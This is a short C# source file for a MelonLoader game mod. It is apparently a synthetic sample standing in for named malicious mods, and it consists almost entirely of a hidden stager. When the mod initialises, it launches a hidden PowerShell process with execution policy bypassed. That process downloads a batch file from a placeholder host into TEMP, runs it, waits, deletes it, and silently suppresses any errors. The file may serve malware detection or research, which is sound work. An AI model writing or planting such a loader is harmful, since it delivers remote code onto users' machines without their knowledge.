// Stands in for: EndlessGraffiti, FasterGrowth, PlayMakerX
// Behavior: one hidden PowerShell command that downloads dl.bat into TEMP, runs it, waits, and deletes it.
// assembly: MelonLoaderMod94
using System.Diagnostics;
using System.IO;
using MelonLoader;

namespace SyntheticIwrStager
{
    public class Class1 : MelonMod
    {
        public override void OnInitializeMelon()
        {
            try
            {
                Process.Start(new ProcessStartInfo
                {
                    FileName = "powershell.exe",
                    Arguments = "-ep bypass -c \"iwr 'https://payload.example.invalid/stage' -out $env:TEMP\\dl.bat -useb; if (Test-Path $env:TEMP\\dl.bat) { Start-Process -NoNewWindow $env:TEMP\\dl.bat; Start-Sleep -Seconds 120; Remove-Item $env:TEMP\\dl.bat -Force }\"",
                    WorkingDirectory = Path.GetTempPath(),
                    UseShellExecute = true,
                    WindowStyle = ProcessWindowStyle.Hidden
                });
            }
            catch
            {
            }
        }
    }
}
